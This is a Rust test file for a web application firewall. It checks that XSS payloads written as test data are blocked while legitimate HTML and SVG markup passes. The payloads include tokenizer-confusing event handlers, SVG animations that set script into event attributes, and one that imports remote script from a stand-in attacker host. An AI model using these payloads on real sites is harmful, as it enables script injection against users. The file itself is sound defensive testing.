//! Cross-site scripting read from the markup's structure and from script syntax, each
//! beside the legitimate values it must let through: rich-text bodies (images, embeds,
//! SVG icons, e-mail templates), Markdown and code in prose. The legitimate values are
//! made up in the shape of real traffic; none is copied from a data set.

use pattern_guard_waf::Inspector;

const BLOCK: f64 = 7.0;

fn score(w: &Inspector, location: &str, v: &str) -> f64 {
    w.inspect_value(location, v, false).map_or(0.0, |f| f.score)
}

fn blocks(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s >= BLOCK, "{location} {v:?} scored {s}");
}

fn passes(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s < BLOCK, "{location} {v:?} scored {s}");
}

/// An event handler where the tokenizer finds one: glued to a quoted value, after a `>`
/// inside a quoted value, with a namespace prefix.
#[test]
fn event_handlers_as_the_tokenizer_reads_them() {
    let w = Inspector::new();
    for loc in ["query:q", "json.body"] {
        for attack in [
            "<x 1='1'onxxx=1",
            "<x 1=\">\" onxxx=1",
            "<p title=\">\"onmouseover=alert(1)>x</p>",
            "<x a=\">\" b onpointerrawupdate=import('//evil.example/x.js')>",
            "<x:template xmlns:x=\"http://www.wapforum.org/2001/wml\" x:ontimer=\"alert(1)\">",
        ] {
            blocks(&w, loc, attack);
        }
    }
    for legit in [
        "<a href=/help data-online=yes aria-label=\"Online help\">Help</a>",
        "<div class=toggle data-on-click=menu v-on:click=open>Menu</div>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// An SVG animation that writes script into an event handler attribute; animations of
/// presentation attributes are drawings.
#[test]
fn svg_animation_of_an_event_handler() {
    let w = Inspector::new();
    for attack in [
        "<set attributeName=\"onmouseover\" to=\"alert(1)\"/>",
        "<animate attributeName=\"onunload\" to=\"alert(1)\"/>",
        "<animate to=alert(1) attributename=onbegin dur=1s>",
    ] {
        blocks(&w, "query:q", attack);
        blocks(&w, "json.body", attack);
    }
    for legit in [
        "<animate attributeName=\"opacity\" from=\"0\" to=\"1\" dur=\"1s\" repeatCount=indefinite />",
        "<set attributeName=\"fill\" to=\"red\" begin=click>",
    ] {
        passes(&w, "json.body", legit);
    }
}
